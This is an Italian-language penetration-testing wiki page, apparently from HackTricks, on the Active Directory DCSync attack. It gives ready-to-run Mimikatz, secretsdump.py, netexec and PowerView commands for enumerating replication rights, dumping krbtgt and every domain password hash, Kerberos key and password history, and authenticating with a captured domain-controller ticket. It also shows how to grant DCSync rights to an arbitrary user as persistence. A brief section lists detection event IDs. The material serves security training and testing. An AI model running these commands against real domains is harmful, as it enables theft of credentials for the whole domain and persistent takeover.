# DCSync

{{#include ../../banners/hacktricks-training.md}}

## DCSync

Il permesso **DCSync** implica disporre dei seguenti permessi sul dominio stesso: **DS-Replication-Get-Changes**, **Replicating Directory Changes All** e **Replicating Directory Changes In Filtered Set**.<sup>[[3]](#references)</sup>

**Note importanti su DCSync:**

- L'**attacco DCSync simula il comportamento di un controller di dominio e chiede agli altri controller di dominio di replicare le informazioni** tramite il Directory Replication Service Remote Protocol (MS-DRSR). Poiché MS-DRSR è una funzione valida e necessaria di Active Directory, non può essere disattivata o disabilitata.
- Per impostazione predefinita, solo i gruppi **Domain Admins, Enterprise Admins, Administrators e Domain Controllers** dispongono dei privilegi necessari.
- In pratica, per un **DCSync completo** servono **`DS-Replication-Get-Changes` + `DS-Replication-Get-Changes-All`** sul contesto dei nomi del dominio. `DS-Replication-Get-Changes-In-Filtered-Set` viene spesso delegato insieme a questi permessi, ma da solo è più rilevante per sincronizzare **attributi riservati / filtrati per RODC** (ad esempio i segreti legacy in stile LAPS) che per un dump completo di krbtgt.<sup>[[2]](#references)</sup>
- Se le password di alcuni account sono memorizzate con crittografia reversibile, Mimikatz offre un'opzione per restituirle in testo in chiaro.

### <span class="translation-source-anchor" id="enumeration"></span>Enumerazione

Verifica chi dispone di questi permessi usando `powerview`:

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{($_.ObjectType -match 'replication-get') -or ($_.ActiveDirectoryRights -match 'GenericAll') -or ($_.ActiveDirectoryRights -match 'WriteDacl')}
```

Se vuoi concentrarti sui **principal non predefiniti** con diritti DCSync, escludi i gruppi predefiniti abilitati alla replica e controlla solo i trustee inattesi:

```powershell
$domainDN = "DC=dollarcorp,DC=moneycorp,DC=local"
$default = "Domain Controllers|Enterprise Domain Controllers|Domain Admins|Enterprise Admins|Administrators"
Get-ObjectAcl -DistinguishedName $domainDN -ResolveGUIDs |
  Where-Object {
    $_.ObjectType -match 'replication-get' -or
    $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl'
  } |
  Where-Object { $_.IdentityReference -notmatch $default } |
  Select-Object IdentityReference,ObjectType,ActiveDirectoryRights
```

### <span class="translation-source-anchor" id="exploit-locally"></span>Sfruttamento in locale

```bash
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\krbtgt"'
```

### <span class="translation-source-anchor" id="exploit-remotely"></span>Sfruttamento da remoto

```bash
secretsdump.py -just-dc <user>:<password>@<ipaddress> -outputfile dcsync_hashes
[-just-dc-user <USERNAME>] #To get only of that user
[-ldapfilter '(adminCount=1)'] #Or scope the dump to objects matching an LDAP filter
[-just-dc-ntlm] #Only NTLM material, faster/cleaner when you don't need Kerberos keys
[-pwd-last-set] #To see when each account's password was last changed
[-user-status] #Show if the account is enabled/disabled while dumping
[-history] #To dump password history, may be helpful for offline password cracking
```

Esempi pratici con ambito definito:<sup>[[1]](#references)</sup>

```bash
# Only the krbtgt account
secretsdump.py -just-dc-user krbtgt <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Only privileged objects selected through LDAP
secretsdump.py -just-dc-ntlm -ldapfilter '(adminCount=1)' <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Add metadata and password history for cracking/reuse analysis
secretsdump.py -just-dc-ntlm -history -pwd-last-set -user-status <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>
```

### <span class="translation-source-anchor" id="dcsync-using-a-captured-dc-machine-tgt-ccache"></span>DCSync usando un TGT acquisito del computer DC (ccache)

Quando esamini un servizio su un controller di dominio, distingui la relativa identità del servizio locale da quella di rete. [Microsoft documenta](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/configure-windows-service-accounts-and-permissions) che gli account virtuali di SQL Server (`NT SERVICE\...`) accedono alle risorse di rete usando l'account computer dell'host. Su un controller di dominio, questo può rendere rilevante l'account computer del DC nella verifica dei diritti di replica, ma il solo accesso al servizio non garantisce di poter esportare un TGT del computer né di disporre di un'autenticazione DCSync utilizzabile. Verifica l'identità effettiva del servizio, il contesto di autenticazione in uscita, i ticket o le credenziali disponibili e i diritti di replica effettivi prima di considerare questa una possibile via.

Negli scenari in modalità export con delega non vincolata, potresti acquisire un TGT del computer del controller di dominio (ad es. `DC1$@DOMAIN` per `krbtgt@DOMAIN`). Puoi quindi usare quella ccache per autenticarti come DC ed eseguire DCSync senza password.<sup>[[5]](#references)</sup>

```bash
# Generate a krb5.conf for the realm (helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# netexec helper using KRB5CCNAME
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Or Impacket with Kerberos from ccache
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Note operative:

- **Il percorso Kerberos di Impacket contatta prima SMB** , prima della chiamata DRSUAPI. Se l'ambiente applica la **convalida del nome SPN di destinazione**, un dump completo potrebbe non riuscire con `Policy SPN target name validation might be restricting full DRSUAPI dump. Try -just-dc-user`.
- In tal caso, richiedi prima un ticket di servizio **`cifs/<dc>`** per il DC di destinazione oppure ripiega su **`-just-dc-user`** per ottenere subito l'account necessario.
- Quando si dispone solo di diritti di replica inferiori, la sincronizzazione in stile LDAP/DirSync può comunque esporre attributi **confidenziali** o **filtrati per RODC** (ad esempio il legacy `ms-Mcs-AdmPwd`) senza una replica completa di krbtgt.<sup>[[2]](#references)</sup>

`-just-dc` genera 3 file:

- uno con gli **hash NTLM**
- uno con le **chiavi Kerberos**
- uno con le password in chiaro da NTDS per tutti gli account con [**crittografia reversibile**](https://docs.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/store-passwords-using-reversible-encryption) abilitata. Puoi trovare gli utenti con crittografia reversibile con

  ```bash
  Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} |select samaccountname,useraccountcontrol
  ```

### <span class="translation-source-anchor" id="persistence"></span>Persistenza

Se sei un amministratore di dominio, puoi concedere queste autorizzazioni a qualsiasi utente con l'aiuto di PowerView:<sup>[[3]](#references)</sup>

```bash
Add-ObjectAcl -TargetDistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -PrincipalSamAccountName username -Rights DCSync -Verbose
```

Gli operatori Linux possono fare lo stesso con `bloodyAD`:

```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASSWORD>' add dcsync <TRUSTEE>
```

Poi puoi **verificare che i 3 privilegi siano stati assegnati correttamente all'utente** cercandoli nell'output di (dovresti riuscire a vedere i nomi dei privilegi nel campo "ObjectType"):

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{$_.IdentityReference -match "student114"}
```

### <span class="translation-source-anchor" id="mitigation"></span>Mitigazione

- ID evento di sicurezza 4662 (la Criteri di controllo per l'oggetto deve essere abilitata) – È stata eseguita un'operazione su un oggetto<sup>[[4]](#references)</sup>
- ID evento di sicurezza 5136 (la Criteri di controllo per l'oggetto deve essere abilitata) – È stato modificato un oggetto del servizio directory
- ID evento di sicurezza 4670 (la Criteri di controllo per l'oggetto deve essere abilitata) – Sono state modificate le autorizzazioni di un oggetto
- AD ACL Scanner - Crea e confronta report delle ACL. [https://github.com/canix1/ADACLScanner](https://github.com/canix1/ADACLScanner)

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Registro delle modifiche di Impacket](https://github.com/fortra/impacket/blob/master/ChangeLog.md)
- [2] [DirSync: sfruttare Replication Get-Changes e Get-Changes-In-Filtered-Set](https://simondotsh.com/infosec/2022/07/11/dirsync.html)
- [3] [DCSync: estrarre gli hash delle password dal controller di dominio](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/dump-password-hashes-from-domain-controller-with-dcsync)
- [4] [DCSync](https://yojimbosecurity.ninja/dcsync/)
- [5] [HTB: Delegate — credenziali SYSVOL → Kerberoast mirato → delega non vincolata → DCSync per ottenere i privilegi di amministratore di dominio](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)

{{#include ../../banners/hacktricks-training.md}}
